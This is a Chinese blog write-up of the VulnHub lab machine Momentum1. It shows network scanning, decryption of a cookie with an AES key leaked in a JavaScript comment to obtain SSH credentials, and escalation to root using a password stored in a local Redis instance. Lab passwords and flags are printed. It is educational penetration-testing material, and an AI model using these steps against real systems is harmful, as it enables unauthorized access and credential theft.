+++
date = '2026-12-03T20:40:26+08:00'
draft = false
title = '[VulnHub靶机]Momentum1渗透记录'
tags = ['渗透','Vulnhub','Redis']
categories = ["靶机渗透"]
+++

## 主机发现&端口扫描

攻击机IP: 10.10.10.3  
靶机IP: 10.10.10.31

```shell
┌──(kali㉿kali)-[~/Momentum1]
└─$ sudo arp-scan -l
Interface: eth0, type: EN10MB, MAC: 00:0c:29:5f:ca:d5, IPv4: 10.10.10.3
Starting arp-scan 1.10.0 with 256 hosts (https://github.com/royhills/arp-scan)
10.10.10.1      00:50:56:c0:00:08       VMware, Inc.
10.10.10.2      00:50:56:fc:41:2a       VMware, Inc.
10.10.10.31     00:0c:29:35:7c:d5       VMware, Inc.
10.10.10.254    00:50:56:f8:1d:31       VMware, Inc.

4 packets received by filter, 0 packets dropped by kernel
Ending arp-scan 1.10.0: 256 hosts scanned in 2.037 seconds (125.68 hosts/sec). 4 responded
```

探测开放端口

```shell
┌──(kali㉿kali)-[~/Momentum1]
└─$ sudo nmap -sT --min-rate 10000 -p- 10.10.10.31               
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-03 21:05 +0800
Nmap scan report for 10.10.10.31
Host is up (0.00083s latency).
Not shown: 65533 closed tcp ports (conn-refused)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
MAC Address: 00:0C:29:35:7C:D5 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 2.39 seconds
```

详细扫描

```shell
┌──(kali㉿kali)-[~/Momentum1]
└─$ sudo nmap -sT -sV -sC -O -p22,80 10.10.10.31
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-03 21:05 +0800
Nmap scan report for 10.10.10.31
Host is up (0.00062s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey:
|   2048 5c:8e:2c:cc:c1:b0:3e:7c:0e:22:34:d8:60:31:4e:62 (RSA)
|   256 81:fd:c6:4c:5a:50:0a:27:ea:83:38:64:b9:8b:bd:c1 (ECDSA)
|_  256 c1:8f:87:c1:52:09:27:60:5f:2e:2d:e0:08:03:72:c8 (ED25519)
80/tcp open  http    Apache httpd 2.4.38 ((Debian))
|_http-title: Momentum | Index
|_http-server-header: Apache/2.4.38 (Debian)
MAC Address: 00:0C:29:35:7C:D5 (VMware)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Aggressive OS guesses: OpenWrt 21.02 (Linux 5.4) (97%), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3) (97%), Linux 4.15 - 5.19 (97%), Linux 4.19 (96%), Linux 6.0 (96%), Linux 5.0 - 5.14 (95%), Linux 5.4 - 5.10 (94%), Linux 2.6.32 (94%), Linux 4.15 (94%), Linux 5.14 - 6.8 (94%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 10.84 seconds
```

漏洞扫描

```shell
┌──(kali㉿kali)-[~/Momentum1]
└─$ sudo nmap --script=vuln -p22,80 10.10.10.31                 
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-03 21:06 +0800
Nmap scan report for 10.10.10.31
Host is up (0.00024s latency).

PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
|_http-csrf: Couldn't find any CSRF vulnerabilities.
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
|_http-dombased-xss: Couldn't find any DOM based XSS.
| http-enum: 
|   /css/: Potentially interesting directory w/ listing on 'apache/2.4.38 (debian)'
|   /img/: Potentially interesting directory w/ listing on 'apache/2.4.38 (debian)'
|   /js/: Potentially interesting directory w/ listing on 'apache/2.4.38 (debian)'
|_  /manual/: Potentially interesting folder
MAC Address: 00:0C:29:35:7C:D5 (VMware)

Nmap done: 1 IP address (1 host up) scanned in 31.51 seconds
```

## Web渗透

浏览器访问80端口

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Momentum1/%E8%AE%BF%E9%97%AE80%E7%AB%AF%E5%8F%A3.avif)

访问/js/, 发现main.js

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Momentum1/js.avif)

```javascript
function viewDetails(str) {

  window.location.href = "opus-details.php?id="+str;
}

/*
var CryptoJS = require("crypto-js");
var decrypted = CryptoJS.AES.decrypt(encrypted, "SecretPassphraseMomentum");
console.log(decrypted.toString(CryptoJS.enc.Utf8));
*/
```

注意到注释中有AES-CBC解密代码, 并且硬编码了key`SecretPassphraseMomentum`

对details.php进行了一些测试, 应该没有SQL注入和文件包含漏洞, 打开浏览器开发者工具, 在Network中发现存在cookie, 值是base64字符串

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Momentum1/cookie.avif)

解码发现是以`Salted__`开头的乱码, 判断是OpenSSL的Salted__格式密文

```shell
┌──(kali㉿kali)-[~/Momentum1]
└─$ echo 'U2FsdGVkX193yTOKOucUbHeDp1Wxd5r7YkoM8daRtj0rjABqGuQ6Mx28N1VbBSZt' | base64 -d
Salted__w�3�:�lw��U�w��bJ
                         �=+�j�:3�7U[&m
```

解密, crypto-js会自动识别, 无需atob解码

```javascript
var CryptoJS = require("crypto-js");
var decrypted = CryptoJS.AES.decrypt("U2FsdGVkX193yTOKOucUbHeDp1Wxd5r7YkoM8daRtj0rjABqGuQ6Mx28N1VbBSZt", "SecretPassphraseMomentum");
console.log(decrypted.toString(CryptoJS.enc.Utf8));
```

```shell
┌──(kali㉿kali)-[~/Momentum1]
└─$ node decrypt.js
auxerre-alienum##
```

也可以用openssl解密, CryptoJS默认用 MD5 做 EVP_BytesToKey, 所以要指定-md md5

```shell
┌──(kali㉿kali)-[~/Momentum1]
└─$ echo 'U2FsdGVkX193yTOKOucUbHeDp1Wxd5r7YkoM8daRtj0rjABqGuQ6Mx28N1VbBSZt' | openssl enc -d -aes-256-cbc -base64 -md md5 -pass pass:'SecretPassphraseMomentum'        
*** WARNING : deprecated key derivation used.
Using -iter or -pbkdf2 would be better.
auxerre-alienum##
```

这个字符串很像是一个用户名-密码对, 尝试组合登录, 最终以用户名`auxerre`, 密码`auxerre-alienum##`成功登录

```shell
┌──(kali㉿kali)-[~/Momentum1]
└─$ ssh auxerre@10.10.10.31
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
auxerre@10.10.10.31's password: 
Linux Momentum 4.19.0-16-amd64 #1 SMP Debian 4.19.181-1 (2021-03-19) x86_64

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
Last login: Thu Apr 22 08:47:31 2021
auxerre@Momentum:~$
```

读取第一面flag

```shell
auxerre@Momentum:~$ ls -lah
total 28K
drwxr-xr-x 3 auxerre auxerre 4.0K Apr 22  2021 .
drwxr-xr-x 3 root    root    4.0K Apr 19  2021 ..
-rw------- 1 auxerre auxerre    0 Apr 22  2021 .bash_history
-rw-r--r-- 1 auxerre auxerre  220 Apr 19  2021 .bash_logout
-rw-r--r-- 1 auxerre auxerre 3.5K Apr 19  2021 .bashrc
-rw-r--r-- 1 auxerre auxerre  807 Apr 19  2021 .profile
drwx------ 2 auxerre auxerre 4.0K Apr 21  2021 .ssh
-rwx------ 1 auxerre auxerre  146 Apr 22  2021 user.txt
auxerre@Momentum:~$ cat user.txt 
[ Momentum - User Owned ]
---------------------------------------
flag : 84157165c30ad34d18945b647ec7f647
---------------------------------------
```

## 权限提升

查看靶机网络状态, 发现6379端口, 这应该是Redis服务

```shell
auxerre@Momentum:~$ ss -tuln
Netid          State           Recv-Q          Send-Q                    Local Address:Port                     Peer Address:Port
udp            UNCONN          0               0                               0.0.0.0:68                            0.0.0.0:*
tcp            LISTEN          0               128                             0.0.0.0:22                            0.0.0.0:*             
tcp            LISTEN          0               128                           127.0.0.1:6379                          0.0.0.0:*             
tcp            LISTEN          0               128                                   *:80                                  *:*             
tcp            LISTEN          0               128                                [::]:22                               [::]:*             
tcp            LISTEN          0               128                               [::1]:6379                             [::]:*
```

连接Redis

```shell
auxerre@Momentum:~$ redis-cli 
127.0.0.1:6379>
```

Redis是一个键值（Key-Value）数据库, 使用KEY *查看数据库中的所有键

```shell
127.0.0.1:6379> KEYS *
1) "rootpass"
```

使用GET查看键对应的值

```shell
127.0.0.1:6379> GET rootpass
"m0mentum-al1enum##"
```

这应该就是root用户的密码, 切换root用户并读取flag

```shell
auxerre@Momentum:~$ su root
Password: 
root@Momentum:/home/auxerre# whoami; cd /root; ls -lah
root
total 24K
drwx------  3 root root 4.0K Apr 22  2021 .
drwxr-xr-x 18 root root 4.0K Apr 19  2021 ..
-rw-------  1 root root    0 Apr 22  2021 .bash_history
-rw-r--r--  1 root root  570 Jan 31  2010 .bashrc
drwxr-xr-x  3 root root 4.0K Apr 21  2021 .local
-rw-r--r--  1 root root  148 Aug 17  2015 .profile
-rwx------  1 root root  162 Apr 22  2021 root.txt
root@Momentum:~# cat root.txt 
[ Momentum - Rooted ]
---------------------------------------
Flag : 658ff660fdac0b079ea78238e5996e40
---------------------------------------
by alienum with <3
```
